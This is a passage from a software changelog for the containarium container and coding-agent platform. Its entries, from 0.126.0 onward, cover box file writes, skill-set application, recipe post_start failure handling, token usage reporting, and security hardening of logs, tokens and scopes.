  /v1/containers/{username}/files`. The bytes are passed inline, as `content`
  (text) or `content_base64` (binary), at most 2 MiB; the tool never reads a
  file on the MCP server's host. A refusal names its reason, for example
  `refused (INVALID_ARGUMENT)` for a path outside the home directory or
  `refused (DATA_LOSS)` for a checksum mismatch. Needs the `ssh:write` scope.
  Over REST, `WriteBoxFile` errors now keep their status code, so `code
  put-file --http` reports the same refusals as the gRPC transport.
  `docs/BOX-RUN-API.md` now states that the 2 MiB cap is per call and that the
  total is bounded by the box's own disk limit, with no daemon-side quota
  (#3559).
- **`WriteBoxFileStream`: files above 2 MiB, up to 64 MiB** (#3548). A
  client-streaming form of `WriteBoxFile` (`POST /v1/box-files:stream`, a
  header and then data, newline-delimited JSON over REST) with the same path
  rules, ownership, mode, atomic rename and on-box checksum. The daemon writes
  the bytes into its staging file as they arrive. A stream that ends early,
  carries more than its declared size or fails its checksum leaves no file.
  `containarium code put-file` uses it on its own for a file above 2 MiB and
  says so when the daemon is too old. The 2 MiB `WriteBoxFile` call is
  unchanged. Advertised as the `box_files_stream` capability.
- **`containarium code install` records the installed coding agent** (#3565). After a Claude install verifies, the CLI calls the new `SetCodingAgent` RPC (`POST /v1/containers/{username}/coding-agent`), so a control plane that keeps a per-box coding-agent record sees an install made over SSH. A server that keeps no such record answers Unimplemented and the install reports nothing to update; recording never fails the install. This daemon keeps no record and answers Unimplemented after its usual container-write checks.

### Fixed

- **Box-file errors over REST keep their reason** (#3548). `code put-file
  --http` and the MCP `put_file` tool read the daemon's REST error body
  correctly, so a refusal shows as `refused (DATA_LOSS)`,
  `refused (INVALID_ARGUMENT)` and so on rather than as an untyped error. A
  daemon that predates `WriteBoxFile` is now reported as needing an upgrade
  rather than as "Not Found".

## [0.130.0] - 2026-11-05


### Added

- **`WriteBoxFile`: write a file into a box user's home through the daemon** (#3548).
  `PUT /v1/containers/{username}/files` and `containarium code put-file <box>
  <local-file> [<remote-path>]` put one file (at most 2 MiB) where a run on the
  box can read it, with no SSH client and without embedding the bytes in a
  `command` run. The bytes go through the container file API, never a shell. The
  path is relative to the home directory and must stay inside it (no absolute
  path, no `..`, nothing under `.ssh` or `.containarium`); parent directories
  are created `0700`; the file appears whole or not at all, owned by the box user
  with mode `0600` (or `0400`), and replaces an existing file, including a
  symlink at the path, which is replaced rather than written through. An optional
  `sha256` is checked against the bytes on the box before the file appears; a
  mismatch leaves nothing and is `DATA_LOSS`. Same access as `StartBoxRun`
  (`ssh:write`, box owner or collaborator). Advertised as the `box_files`
  capability in `SystemInfo.capabilities`.

### Changed

- **A recipe whose `post_start` failed silently now fails its deploy** (#3545, follows #3542). Every `post_start` in the catalog already runs under `set -euo pipefail`, so a recipe that stopped partway and was reported deployed is now reported failed (synchronous deploy: an `Internal` error naming the box and exit status). Skill and crew runs share the same path and are affected the same way. A failed `post_start` also skips exposing the recipe's ports (fail closed): an asynchronous deploy leaves the box running with no route, and the daemon journal line now says `ports were not exposed`. A step that exits 0 with output past the exec capture cap still succeeds, but a timeout or transport error that also exceeded the cap now fails the step instead of passing.

### Fixed

- **A directory or an odd timestamp at the skill-set apply marker path no longer blocks every run over SSH** (#3540, follows #3529). A directory, or a symlink to one, at `~/.claude/skills/.sdlc-skill-sets.applying` used to make every `containarium code run` and MCP `code_run` refuse with "kept changing"; it is now cleared as a stale marker (a symlink is removed as a link, its target untouched), and the apply's own write replaces it. A file there dated before 1970 or far in the future no longer makes the check fail. A stale marker the box user cannot remove now refuses with `a stale skill-set apply marker could not be removed ... remove it by hand` instead of reading as an apply in progress. The "could not re-check" warning no longer carries the box's own error text.
- **Skill-set apply refusals are described accurately, and a test race is gone** (#3541). The `apply_box_skill_sets` tool description and `containarium code skill-sets --help` now list both `RUN_IN_PROGRESS` (a run, or run starts that held the box for the 30s wait) and `APPLY_IN_PROGRESS` (another apply still installing). An apply whose wait for the box ends just as the box frees up now takes it instead of being refused, and the refusal with no run start in flight no longer prints an empty list. `docs/BOX-RUN-API.md` names `DEADLINE_EXCEEDED` for a caller deadline.
- **A skill or crew run no longer reuses a half-prepared box silently** (#3546). When the recipe `post_start` of a skill's box failed, or the daemon stopped while it ran, the box was left behind and the next run reused it without running `post_start`, so the first run failed and the second appeared to succeed on a box that was never set up. A recipe deploy now sets `user.containarium.post_start_pending` on the box before `post_start` and removes it only when `post_start` succeeds. A run that finds the key on the box it would reuse runs `post_start` again; if it fails again the run fails with `FailedPrecondition` naming the box, and the box is kept for debugging (delete it to get a fresh one on the next run). A box whose `post_start` succeeded, or one made before this release, is reused as before.
- **Two runs of one skill no longer run its box's `post_start` at the same time** (#3555). A run that reached a skill's box while the first deploy was still running `post_start` started a second `post_start` in the same box, and could remove the not-prepared key before the first one finished, so a failing first `post_start` left the box unmarked and the next run reused it silently. The deploy now holds a per-box lock until its `post_start` is done, and a run that would reuse the box waits for it (or stops waiting when its own request is cancelled) and then reads the box again; two first runs of one skill both succeed on one box. A direct `recipe deploy` of a name that is still being prepared fails at once with `FailedPrecondition` instead of waiting. When the daemon cannot write the not-prepared key, the failure is now reported in the `post_start` error, or as a warning in an async deploy's message, instead of only in the daemon log; the deploy still goes on and no box is deleted.

### Upgrading

- **Skill and crew runs now fail visibly on a box whose recipe `post_start` did not finish** (#3545, #3546, #3555). Before, a `post_start` that failed or was cut short was reported as deployed and the next run reused the box unprepared, so a run could appear to work on a box that was never set up. Now a failed `post_start` fails the deploy (and the skill or crew run that shares its path), keeps the recipe's ports closed (an asynchronous deploy leaves the box running with no route and the daemon journal says `ports were not exposed`), and marks the box `user.containarium.post_start_pending`. The next run that finds the mark runs `post_start` again; if that fails too, the run fails with `FailedPrecondition` naming the box and the box is kept for debugging (delete it to get a fresh one). A box whose `post_start` succeeded, and boxes made before this release, are reused as before. After upgrading, a run that used to appear to succeed on a half-prepared box can fail: check the daemon journal for `post_start failed`. No flag or host-side step is needed.

## [0.129.1] - 2026-11-04


### Fixed

- **A run started over SSH no longer starts while `ApplyBoxSkillSets` is installing skills** (#3529).
  `containarium code run` (agent and `--command` runs) and the MCP `code_run`
  tool are refused before launching, with a message naming the apply, while
  an apply on that box is in flight. The apply holds a marker beside the
  skills (`~/.claude/skills/.sdlc-skill-sets.applying`, written as the box
  user) and removes it when it returns, including on failure. The SSH path
  reads it with no daemon call, and reads it again right after the start: a
  run that began in the instant before an apply took the marker is stopped
  and refused, so either the apply sees the run or the run sees the apply.
  The marker is a lease, renewed while the apply runs: one left by a daemon
  that died mid-apply lapses within 10 minutes, and the next run clears it
  with a warning and starts. A stale marker of any content (unreadable, over
  4 KiB, not JSON) is cleared the same way, and only if it is still the file
  that was checked, so a new apply's marker written in between still refuses
  the run. A backward box-clock step of more than about a minute during a
  live apply can make its marker read as stale until the next renewal (at
  most 200 seconds).
- **A second `ApplyBoxSkillSets` on a box whose first apply is still installing is refused as `APPLY_IN_PROGRESS`** (#3537), not as `RUN_IN_PROGRESS` with an empty list of run starts. The 30-second cap message no longer says the named run starts "did not finish": it says the box was busy with run starts for 30s and names the starts still in flight at that moment, if any. A steady stream of overlapping run starts can still keep an apply off the gate for the whole cap. The per-box run-start record also no longer keeps an empty entry after the last start returns. The cap, cancellation and both refusals are described in `docs/BOX-RUN-API.md`.
- **The `slides-agent` recipe pulls the image published with the daemon's own release** (#3542).
  The image tag no longer follows the caller's `release` parameter, so a
  `release` pinned to a tag older than the recipe no longer fails the pull
  and leaves the box without its dev server and proxy. The daemon now
  exports its own release tag to every recipe's `post_start` as
  `CONTAINARIUM_RELEASE` (no parameter can set it; empty on a daemon build
  that is not a release, where the slides step refuses and asks for
  `slides_image`). `slides_image` still overrides the image, and `release`
  still picks the agent-box binary and the SDLC skills bundle as before.
- **A `post_start` that exits non-zero now fails the recipe deploy** (#3542).
  The exit status of the `post_start` script was dropped, so a failed step
  (for example an image pull that 404s) reported the deploy as done on the
  synchronous path and logged nothing on the async path. The synchronous
  deploy now returns `post_start failed on <box>: exit status N`, and the
  async path logs `[recipe] async post_start failed on ...` with the exit
  status in the daemon journal. The script's output is not copied into the
  log.

### Upgrading

- **Recipe deploys now report a failing `post_start`, and the slides image needs a release daemon or `slides_image`** (#3542). A recipe whose `post_start` script exits non-zero used to be reported as deployed (synchronous path) or logged nothing (async path). It now returns `post_start failed on <box>: exit status N` on the synchronous path and logs `[recipe] async post_start failed on <box> (recipe <id>)` on the async one, so a deploy or a recipe that appeared to work before can now show as failed: check the daemon journal after upgrading and fix the failing step. The slides-agent recipe pulls the image tagged with the daemon's own release; on a daemon build that is not a release (empty release tag) the slides step refuses and asks for the `slides_image` parameter. The `release` parameter still picks the agent-box binary and the SDLC skills bundle. No flag or host-side step is needed.

## [0.129.0] - 2026-11-04


### Added

- **MCP tool `apply_box_skill_sets` re-applies a box's SDLC skill sets** (#3511).
  A thin wrapper over the function `containarium code skill-sets` calls, so an
  agent can make a box's installed sets exactly a target list (an empty list
  removes every set) at an optional release. It reports what was installed,
  removed or unchanged; the typed refusals `RUN_IN_PROGRESS`,
  `SET_PREDATES_MANIFEST` and `UNKNOWN_SKILL_SET` are returned with their
  reason, now also over the REST transport, which previously dropped the error
  details. Invalid input is rejected before any request is made.
- **`containarium code bootstrap <box>` re-applies a bootstrap bundle without re-installing the agent** (#3512).
  It runs only the bundle step of `code install --bootstrap-url`: no engine,
  agent-box or skills reinstall, and `~/.containarium/code.json` is left
  alone. The URL comes from `--url`, or from `--url-cmd '<command>'`, which
  runs through your shell with `CONTAINARIUM_BOX` set and prints the URL on
  its first line; a hook still running after 30s is killed. The hook runs
  only after the SSH preflight has confirmed that the box is reachable,
  accepts your key, and has a writable home, `curl` and `tar`. So a one-shot
  URL is not requested for a box that fails those checks, though the fetch
  itself can still fail afterwards. `--url` and `--url-cmd` together is an
  error. See
  `docs/integrations/coding-agent.md`.

### Changed

- **`code install --bootstrap-url` checks the box before it uses the URL, and says whether a failed bundle step spent it** (#3512).
  A bundle URL may be one-shot. Before the first install script, one silent
  SSH round trip confirms the box is reachable, accepts the key, has a
  writable home and a temp directory, and has `curl` and `tar`; a failure
  there reports that nothing was requested or applied. The bundle step now
  fetches and applies separately. A download that never reached the server
  (host not resolved, connection refused) reports that the URL was not
  consumed and a retry is safe. A download that reached the server and then
  failed (an HTTP error such as 404 or 410, or a broken transfer) reports
  that the URL may already be consumed: if a retry fails, request a new one.
  A bundle with no `apply.sh` or a failing `apply.sh` reports that the URL is
  spent and a new one must be requested. The URL is never printed. "box not found" now names the server
  that was asked and, when your login records one, the organization and
  account it is bound to.

### Fixed

- **A run no longer starts while `ApplyBoxSkillSets` is installing skills** (#3510).
  `StartBoxRun` (engine and command runs) is refused with `FAILED_PRECONDITION`
  and the typed reason `BOX_SKILL_SETS_REFUSAL_APPLY_IN_PROGRESS` naming the box
  while an apply on that box is in flight, before the run touches the box, so it
  never reads or stages a half-written `~/.claude/skills` tree. Retry once the
  apply has returned; there is no queueing. An apply that arrives while a run is
  starting waits for that start to finish and then refuses with `RUN_IN_PROGRESS`.
- **`ApplyBoxSkillSets` no longer waits on a stuck run start without limit** (#3530).
  It retries for the per-box gate until the request is cancelled or 30 seconds
  have passed, then refuses with `RUN_IN_PROGRESS` naming the run start that holds
  it. An apply that is only waiting no longer makes runs on that box fail with the
  "is applying skill sets" refusal; that message now means an apply is installing.

## [0.128.0] - 2026-11-04


### Added

- **Per-target preemption metrics for `--watch-spot-vm`** (#3485). Each watched VM now appears on the sentinel's `/metrics` and, with `--metrics-export`, in the pushed series: `sentinel_preempted_total{backend="<target>"}`, `sentinel_recovered_total{backend="<target>"}`, `sentinel_watch_target_down{backend="<target>"}` (1 while the VM is known down) and `sentinel_watch_target_last_preemption_timestamp_seconds{backend="<target>"}`. The existing unlabeled series still describe the primary backend and are unchanged; a preemption found by the status poll is counted like an event-driven one.
- **Re-apply a box's SDLC skill sets without re-creating it** (#3374). The new
  `ApplyBoxSkillSets` RPC (`POST /v1/containers/{username}/skill-sets:apply`)
  and its thin CLI, `containarium code skill-sets <box> --skill-sets <ids>`,
  make a running box's installed skill sets exactly the given list: newly
  listed sets are installed, sets the box's manifest records and the list
  omits are removed (only the skill directories that set installed; skills
  installed by hand are never touched), and the files of sets kept are
  refreshed to the release's pin. The call is idempotent and reports what it
  installed and removed. It is refused with a typed reason, carried in the
  error details, under a run in progress (`RUN_IN_PROGRESS`), for an unknown
  set id (`UNKNOWN_SKILL_SET`), or when a set installed before the per-box
  manifest existed would be removed (`SET_PREDATES_MANIFEST`; keep it in the
  list once to adopt it). Runs as the box's own user through the same
  installer `code install --skill-sets` uses. Advertised as `box_skill_sets`
  in `SystemInfo.capabilities`.
- **Run token usage contract** (#3467). `BoxRun`, `RunAgentSkillResponse` and `CrewRun` gain a `usage` field (status, per-model input/output/cache token counts, whether a resumed session is included), and `SystemInfo.capabilities` advertises `run_usage`. This first slice defines the contract only: every run reports `UNAVAILABLE` for now, never zero counts.
- **Python toolchain for agent-runtime boxes** (#3491). The `agent-runtime`
  recipe takes an opt-in `toolchains` parameter; `toolchains=python` installs
  `python3-venv`, `python3-pip` and `python3-pytest`, and the new `agent-python`
  helper (shipped in the agent-runtime bundle) creates a venv for a checkout,
  installs the dependencies the repo itself declares (`requirements*.txt`, then
  the project from `pyproject.toml` / `setup.cfg`) and runs its tests. The new
  `agent-test` helper runs any test command and reports that it ran, with its
  exit status. Every helper failure ends with one `<helper>: error:` line
  (diagnostics such as pip's log tail may precede it); an unreachable package
  index under restricted egress names the hosts to allow (`pypi.org`,
  `files.pythonhosted.org`). An empty `toolchains` (the default) changes
  nothing; an unknown value fails provisioning.
- **Box runs report token usage** (#3467). `ListBoxRuns` now fills `BoxRun.usage` for a finished `structured_output` run from the engine's JSON result: per-model input, output and cache token counts when the engine reports them per model, otherwise one aggregate row. A run that resumed a session is flagged because its counts are cumulative. A plain-text, invalid, oversized or still-running run reports `UNAVAILABLE`, never zero counts.
- **Token usage on skill and graph crew runs** (#3467). `RunAgentSkill`, `PlanTaskGraph` and task-graph crew runs now fill `usage` from what the in-box Claude engine reported: per model when it reports per-model counts, otherwise one aggregate row. A run resumed for its final message is flagged with `includes_prior_session`. Missing, malformed or negative counts report `UNAVAILABLE`, never zeros. Crews whose members answer over A2A report `UNAVAILABLE` for now.

### Changed

- **Birth idle-stop parity for local CLI and MCP creates** (#524). Local CLI creation now records the start clock before enabling idle-stop, while MCP `create_container` accepts an optional `idle_stop_minutes` setting to apply the existing policy at creation.
  Existing boxes and default-off behavior on self-hosted deployments are unchanged.
- **`tests_run` in a skill artifact is what the box observed** (#3491). The
  in-box agent runtime now sets a final output's top-level `tests_run` from the
  test-command executions it saw in the run (reported by `agent-test` and
  `agent-python test`), not from the model's own claim, and journals a status
  line when it changes the value. A `tests_run` passed through from the task
  input (as `diff-reviewer` relays the implementer's) is left as it is. The
  `issue-implementer` prompt now asks for tests to run through those helpers;
  a run whose tests ran any other way reports `tests_run: false`.

### Fixed

- **New Boxes honor auto-sleep, and HTTP wake waits for the application** (follow-up to #524).
  Running Boxes now record their initial start time before auto-sleep is enabled,
  so an idle Box created with an auto-sleep policy can stop without a manual restart.
  If the start-time stamp fails, the policy is not silently enabled.
  On HTTP wake, the readiness probe follows the Box's current IP and waits for
  the route's TCP port to accept connections within the original timeout. A Box
  being Running alone is no longer treated as an application-ready signal;
  a wake that is not ready returns a retryable response instead of forwarding
  the first request prematurely to an unopened port.
  Re-enabling a policy preserves the existing idle clock, activity-query errors
  do not count as idleness, and multiple routes use their own authorized ports.

### Security

- **Remaining daemon logs and CLI tables escape tenant-supplied names, and
  CI keeps it that way** (#3457). Log lines from the model gateway,
  credential watch, auto-sleep, wake proxy, capacity drain, security scanner,
  SSH key registry, secrets, backups, Kubernetes boxes and the cloud session
  sync now write box names, usernames, tenants, skill ids, key owners, model
  names and route domains with Go `%q` quoting. The `info` user list,
  the anonymous box list, `network-policy list`, `security scan-opt-in list` and
  `audit query --raw` username column now print those values through the
  same control-character escape as the other CLI tables. A new unit test
  fails the build when a log call or a CLI table row prints a known
  tenant-controlled field with `%s` or `%v`. Log filters that match the old
  unquoted form need updating: values now appear in double quotes, e.g.
  `tenant="acme"` instead of `tenant=acme`.
- **Reads from boxes and peers are capped in size** (#3469). Command output
  captured from a box (16 MiB per stream), whole-file reads out of a box
  (64 MiB), and the response bodies the daemon and the MCP server read whole
  from peer daemons, a box's A2A server and the daemon API (16 MiB) are now
  capped, so a box that prints without end or a peer that answers with an
  endless body can no longer grow the daemon's memory until it is killed. A
  read over its cap returns the first bytes up to the cap with a "data
  exceeds the N-byte limit (truncated)" error; reads under the cap behave
  exactly as before. Larger file transfers use the streaming read, which is
  not capped.
- **Incus operation waits have a deadline** (#3470). The daemon used to wait
  forever on an Incus operation that never completed, holding the request
  (and any lock it held) indefinitely. Every wait in the Incus client is now
  bounded: control operations (start, stop, freeze, delete, rename, config,
  label, ACL and device updates) by 10 minutes, data-sized operations
  (creating an instance, publishing an image, creating a backup, importing
  one) by 6 hours, and commands run inside a box without an explicit timeout
  by 24 hours. A wait that runs out fails with an error saying the operation
  did not complete in time, which Go callers can match with
  `errors.Is(err, incus.ErrOperationTimeout)`; the operation itself is not
  cancelled and may still finish. Operations that complete in time behave as
  before, and interactive terminal and console sessions are not bounded.
- **Remaining tenant and peer strings in sentinel, gateway and startup logs
  are quoted** (#3476). A tunnelled backend's id in the backend status line
  and the alert-webhook line, the peer URL in the terminal proxy line, the
  probe error text in the primary-unreachable line, and the account names in
  the startup account-sync lines are now written with Go `%q`, so a newline
  or escape sequence in them no longer starts a log line or reaches the
  terminal. The account-sync lines quote each name separately instead of one
  joined string. Log-format change: the primary-registered line now reads
  `ip="10.0.0.1" port=443` instead of `ip="10.0.0.1":443`; log filters that
  match the old form need updating. Error text appended with `%v` is still
  not quoted (#3472).
- **The remaining backend-id log lines in the sentinel are quoted** (#3484).
  The lines that report a failed status read, a start attempt, a failed
  start, a sent start command, a provisioning backend, and a running backend
  that fails its health check, plus the tunnel-fallback line printed when the
  HTTPS proxy starts, now write the backend id with Go `%q`. A tunnelled
  backend's id is derived from a self-reported spot id, so a newline or
  escape sequence in it can no longer start a forged log line or reach the
  terminal. The terminal peer-dial path was checked and already logs the peer
  URL quoted. Error text appended with `%v` is still not quoted (#3472).
- **slides-agent zero-click login uses a single-use token kept out of the URL
  query** (#3486). The slides-agent image now carries a small in-box login
  helper: `GetWorkspaceAccess` mints a fresh token per call that expires after
  120 seconds and can be redeemed once, and returns
  `/__ws_login#t=<token>`. The token is in the URL fragment, which a browser
  never sends, so it no longer lands in a request line, an access log or a
  `Referer`; the bootstrap page posts it and is served `no-store` and
  `no-referrer`. A replayed token is refused, and a token sent in the query is
  burned. Redemption sets a separate random `__Host-ws_session` cookie
  (`HttpOnly`, `Secure`, `SameSite=None` as before so an iframe embed keeps
  working; the `__Host-` prefix means a site on a sibling subdomain cannot
  plant one), which the proxy checks with the helper on every request and
  strips before the dev server; any valid one of several is accepted, so a
  planted duplicate cannot lock a user out. A helper or box restart ends every
  session. The daemon's mint probe fails on an HTTP error (`curl -f`), the
  helper answers a refusal as JSON with no token, and a mint body that is not
  a well-formed token never becomes a URL. The static per-box token and its
  `ws_auth` cookie are gone from slides-agent boxes; basic auth stays for direct access, though a
  successful basic-auth request no longer sets a cookie. An existing
  slides-agent box keeps the old proxy until it is re-created (or its
  post_start re-run) with the new image; until then the daemon falls back to
  its static token as before. Consumers that build the login URL themselves
  from the token must use the returned `url`, or put the token in the
  fragment. The chat workspace and `agent-workspace` are unchanged.

### Upgrading

- **Check anything that reads large output or files out of a box** (#3469). Command output captured from a box is now capped at 16 MiB per stream and a whole-file read out of a box at 64 MiB; a read over its cap returns the first bytes plus a "data exceeds the N-byte limit (truncated)" error instead of the full content. A script or integration that captured more than that in one call must move to the streaming read, which is not capped. No flag or host step is needed.
- **Slow Incus operations now fail instead of waiting forever** (#3470). Control operations (start, stop, delete, rename, config) time out after 10 minutes, creating an instance, publishing an image or taking a backup after 6 hours, and a command run in a box without its own timeout after 24 hours. The operation is not cancelled and may still finish; the caller gets an error that Go code can match with `errors.Is(err, incus.ErrOperationTimeout)`. A host whose storage routinely needs longer than these limits will now see errors where it used to hang. No flag or host step is needed.

## [0.127.0] - 2026-11-03


### Added

- **Recipe ports can name their authenticated entry point** (#3464). A port in `recipes.yaml` may now carry `role: auth_proxy`, exposed as `role` (`RECIPE_PORT_ROLE_AUTH_PROXY`) on each recipe port in the API and shown by `containarium recipe get`. It marks the port fronted by the recipe's in-box authentication proxy, so tools can pick the gated front door deterministically instead of guessing by position. At most one port per recipe may carry it and it must be HTTP-routed; a recipe that breaks either rule fails to load, as does an unknown role. The built-in `slides-agent`, `agent-workspace` and `librechat` recipes set it. Unset keeps today's behaviour; how ports are exposed does not change.

### Security

- **Daemon logs quote tenant-supplied names** (#3455). `containarium`
  daemon log lines now write tenant-supplied values with Go `%q` quoting:
  usernames, box and container names, tracker connection and project names,
  volume names, secret key names, process names, run ids and token ids. A
  newline or escape sequence in one of these values now shows up escaped
  inside the quotes and no longer starts a new log line or reaches the
  terminal. Error text appended to a log line (`%v` of an error) is not
  quoted yet, so a value carried inside a wrapped error can still break a
  line; that is tracked separately. Log filters that match the old unquoted
  form need updating:
  - values now appear in double quotes, e.g. `user="alice"` instead of
    `user=alice`;
  - run-checkout sweep lines start with
    `[run-checkout-sweep] "<name>-container":` instead of
    `[run-checkout-sweep] <name>-container:`;
  - stderr captured from a box is logged as one escaped, quoted line
    (`stderr="line one\nline two"`) instead of spanning several lines.
- **Sentinel, gateway and container logs quote tenant-supplied names**
  (#3456). Log lines from the sentinel, the HTTP gateway, app routing, the
  ZAP and pentest scanners, box provisioning and the startup account sync now
  write tenant-supplied values with Go `%q` quoting: box names, usernames,
  label keys and values, app names and images, route domains, scan targets,
  and tunnel spot and backend ids. A newline or escape sequence in one of
  these values now shows up escaped inside the quotes and no longer starts a
  new log line or reaches the terminal. Error text appended to a log line
  (`%v` of an error) is not quoted yet. Log filters that match the old
  unquoted form need updating: values now appear in double quotes, e.g.
  `spot "edge-1"` instead of `spot edge-1`.
- **Reclaim idle sandbox spawn rate-limit buckets** (#3471). Buckets for
  inactive callers are removed after a full refill window, preventing the
  per-caller map from retaining every caller seen over the daemon's lifetime.
  Active callers keep their existing rate and burst limits.

## [0.126.0] - 2026-11-03


### Added

- **Traffic persistence recovers in-process after a degraded start** (#3401; part of #2855, on the #3326 helper; split from #3331 by decision Q12 on #3335). With Postgres down at startup the traffic collector ran without a store until the daemon restarted, so no traffic history was recorded; when Postgres did answer, startup built a second collector with the store, which the registered `TrafficService` never used. Traffic persistence is now a late-install family with the readiness entry `containarium.traffic` (`/v1/health?service=…`): `NOT_SERVING` while the store is absent, `SERVING` once it installs, with no restart. The store is installed into the one running collector (an atomic swap; the first store wins), so the traffic API, the eBPF flow feed and auto-sleep keep reading the same collector, its live connections are kept, it is never started a second time, and the retention cleanup starts once. While the store is absent the traffic API still answers live connections from memory and history answers `FAILED_PRECONDITION`. Flows that closed before the store arrived are not persisted (nothing is buffered); a flow still open at install is persisted, with its full counters, when it closes. Auto-sleep now reads the traffic store per check, so its network-activity signal starts once the store installs. Traffic persistence is still wired only when app hosting is enabled.
- **App hosting and route persistence recover in-process after a degraded start** (#3331; part of #2855, on the #3326 helper; decision Q12 on #3335). A daemon that started while Postgres was down used to run without the app-hosting store, the route store and the Caddy route sync until it was restarted. Both are now late-install families. `AppService` is registered whenever app hosting is enabled and answers `UNAVAILABLE` until its store installs; the new readiness entries `containarium.app_hosting` and `containarium.routes` (`/v1/health?service=…`) are `NOT_SERVING` meanwhile and turn `SERVING` at install, with no restart. The route family installs over the shared pool, runs the Caddy set-up boot would have run (server config, PROXY protocol, client-IP trust, the wildcard certificate, the L4 manager) exactly once, creates the route sync job once and starts it with the daemon's serving context, and ensures the management routes. While the route store is absent, route reads and writes answer `UNAVAILABLE` and nothing is applied in Caddy (decision Q13 on #3335): before, with app hosting enabled and Postgres down, a route write could be applied directly in Caddy and would then be removed by the sync job once the store came back. A daemon with no route persistence configured at all keeps the direct-to-Caddy behaviour. The network server, the container delete cascade, the wake proxy and the cloud actuator read the route store through a live accessor; the pentest and ZAP managers follow in the #3332 entry, and traffic persistence follows in the #3401 entry. The standalone route path (app hosting off, Postgres and Caddy configured) now runs the same shared Caddy set-up as the app-hosting path, including the `*.<base-domain>` wildcard certificate when a DNS-01 challenge is configured; before, it ran its own copy of the set-up without the wildcard step.

- The `slides-agent` recipe image is published on release tags as `ghcr.io/footprintai/containarium-slides-agent:v<version>`
  (plus `:v<minor>` and `:latest-stable`, keyless cosign signature, Trivy scan) by `sidecars.yml`, and built and scanned on
  every change to `images/slides-agent/**` by `slides-agent-image.yml` (#3434).
- `slides-agent` recipe (#3434): a coding-agent box plus a prebaked slides image. The image (`images/slides-agent/Dockerfile`)
  bakes Node, the open-slide framework pinned by commit with its dependencies, a headless Chromium with a
  `slides-print-pdf <site> <out.pdf>` entrypoint (one 1920x1080 page per slide page of a built site) and a Caddy auth proxy, so
  a box start installs nothing from a package registry. The proxy fronts every path of the dev server, forwards
  `X-Forwarded-Proto: https`, and refuses unauthenticated requests (the deploy checks this); decks persist under the box
  user's `~/slides`. The recipe shares coding-agent's `post_start` steps through YAML anchors. Publishing the image from the
  release pipeline is a follow-up; `slides_image` points a deploy at a mirror or rehearsal build meanwhile.

### Upgrading

- **`CONTAINARIUM_OTEL_REQUIRE_AUTH=true` without a usable OTel bearer now keeps the OTel collector from starting** (#3443). Before, the daemon logged "collector will NOT enforce auth" and ran the collector with open ingest. Now it does not create, start or reconfigure the collector, logs a DEGRADED line, and reports `containarium.otel_collector_auth` as NOT_SERVING (shown by `containarium doctor`). Check that the bearer source resolves (`CONTAINARIUM_OTEL_BEARER`, `CONTAINARIUM_OTEL_BEARER_FILE` or a writable `/etc/containarium/otel.bearer`) before upgrading; app-emitted telemetry stays off until it does and the daemon restarts. With the flag unset or false nothing changes.
- **The containarium-k8s chart no longer ships a default `daemon.jwtSecret` and refuses to render without one** (#3442).
  `helm install` / `helm upgrade` now fail when the value is empty or still the old placeholder
  (`change-me-please-use-a-real-secret`), which anyone could read in the public chart and use to forge API tokens. An existing
  install that relied on the placeholder must set its own value on upgrade: `--set daemon.jwtSecret="$(openssl rand -hex 24)"`.
  Changing the secret invalidates tokens signed with the old one, so re-mint any tokens issued by that daemon.
- **Tokens that carry a scopes claim now need the matching scope on RPCs that previously checked only role or tenant** (#3419).
  Writes need `containers:write`, reads `containers:read`; network/passthrough/ACL RPCs use `routes:read` / `routes:write`
  (`GetNetworkGuardStatus` uses `security:read`); setting or deleting a coding-tool egress policy needs `network-policy:write`;
  retention reads need `audit:read` and retention writes need the **new** `retention:write` scope. Tokens with no scopes claim keep
  working unless `CONTAINARIUM_STRICT_SCOPES` is on. Check any scoped service token before upgrading; `retention:write` is
  accepted by token minting and skill manifests.
- **Claiming anonymous boxes, ensuring them and setting door config now hold a scoped token to its scope even as admin** (#3419).
  The cloud control plane's token needs `anon:admin` (claim, set door config) and `anon:door` (ensure), or must be unscoped.
  A scoped admin token without them is now refused. Read paths (get door config, list boxes) are unchanged.
- **The container labels REST routes now require a bearer token** (175a1dfd). `GET`/`PUT`/`POST`/`DELETE /v1/containers/{user}/labels`
  need a valid token, the caller must own `{user}` or be admin, scoped tokens need `containers:read` (GET) or `containers:write`
  (other methods), and **only an admin may write or remove the `cloud_org_id` label**. The bundled CLI and client already send the
  token; scripts that called these routes without one now get 401.
- **ClamAV report CSV export is tenant-scoped** (7d5aca91). `GET /v1/security/clamav-reports/export` requires `security:read` for
  scoped tokens; `container_name` is required unless the caller is admin, and a non-admin may only export their own box. Passing
  the token as `?token=` still works but logs a deprecation warning: use the `Authorization` header.
- **Backends need the sentinel's key for signed auto-update** (#3420). The sentinel now signs `/containarium/checksum` and
  `/containarium/version`. A backend verifies them with `CONTAINARIUM_SENTINEL_PUBLIC_KEY` (ed25519) or
  `CONTAINARIUM_SENTINEL_AUTH_SECRET` (HMAC), the same keys peer discovery uses. A host that holds a key refuses an unsigned
  answer; a host with no key logs one warning and continues. **Upgrade sentinels first**, then backends, so a backend never sees
  an unsigned answer. Set `CONTAINARIUM_AUTO_UPDATE_REQUIRE_SIGNED=1` to refuse unsigned answers on every host.
- **Sentinel request signatures now cover the query and body (v2), in two steps** (4cbd9e8c). This release: senders emit both the
  old and the new signature and receivers accept either, so a mixed fleet keeps working. It does **not** close the replay hole
  yet. Once every sentinel, backend and CLI is on this release, set `CONTAINARIUM_SENTINEL_REQUIRE_V2=1` (a boolean) on
  receivers to refuse v1-only requests. There is no exported counter: check the logs for
  `[sentinel-sig] accepted v1-only signature` lines (logged on the first and every 100th) and require v2 only after they stop.
- **Self-host SSH authorization requires the offered key to be one the login holds** (ca3db394). A key removed from an account's
  `authorized_keys` is refused for that login even while its registry row is still active. This changes the premise of decision
  Q14 on #3335 (a stale row used to be allowed while the account kept another key); the reconcile step is unchanged.

### Changed

- **CI pins `aquasecurity/trivy-action` to its v0.36.0 release and keeps the Trivy binary at v0.76.1** (#3402, #3409). All 11 steps (7 workflows) now point at the commit behind the v0.36.0 release tag instead of a `master`-branch commit, and each sets `version: 'v0.76.1'` explicitly: without it the pinned action installs Trivy v0.70.0 by default, six minor versions behind what the previous pin ran. The Trivy version therefore no longer follows action bumps; raise it deliberately.
- **Changelog entries are now one file per PR in `changelog.d/`** (#3461). A PR adds `changelog.d/<number>.<category>.md` instead of editing `CHANGELOG.md`, so open PRs no longer conflict on the changelog. `scripts/changelog-assemble.sh X.Y.Z` builds the release section and deletes the fragments; the tag build fails if any remain. See `changelog.d/README.md`.

### Documentation

